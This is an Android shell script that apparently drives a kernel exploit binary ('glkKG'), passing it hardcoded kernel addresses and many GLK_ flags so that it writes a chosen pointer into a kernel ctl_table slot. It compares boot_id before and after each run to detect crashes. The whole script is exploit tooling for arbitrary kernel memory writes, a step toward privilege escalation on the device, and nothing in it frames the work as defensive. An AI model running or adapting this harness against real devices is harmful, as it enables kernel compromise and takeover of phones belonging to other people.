#!/system/bin/sh
# Plant a chosen pointer into a chosen ctl_table slot and watch boot_id.
#   $1 = tag   $2 = value (becomes table->data on a hit)   $3 = store target
cd /data/local/tmp || exit 1
TAG=${1:-s0}
V=${2:-ffffff80037848d0}
T=${3:-ffffff8003bde700}
LOG=/data/local/tmp/slot_$TAG.log
B0=$(cat /proc/sys/kernel/random/boot_id 2>&1)
env GLK_L5=1 GLK_L5_ORACLE=$V GLK_L5_ORACLE_T=$T GLK_SHIFT=4 \
    GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 \
    GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 \
    GLK_DRIVE=1 GLK_ARM_CHILD=1 \
    timeout 400 ./glkKG --load-prebuilt-profile ./profile.bin > "$LOG" 2>&1
rc=$?
B1=$(cat /proc/sys/kernel/random/boot_id 2>&1)
echo "tag=$TAG T=$T V=$V rc=$rc"
echo "boot_id before=$B0"
echo "boot_id after =$B1"
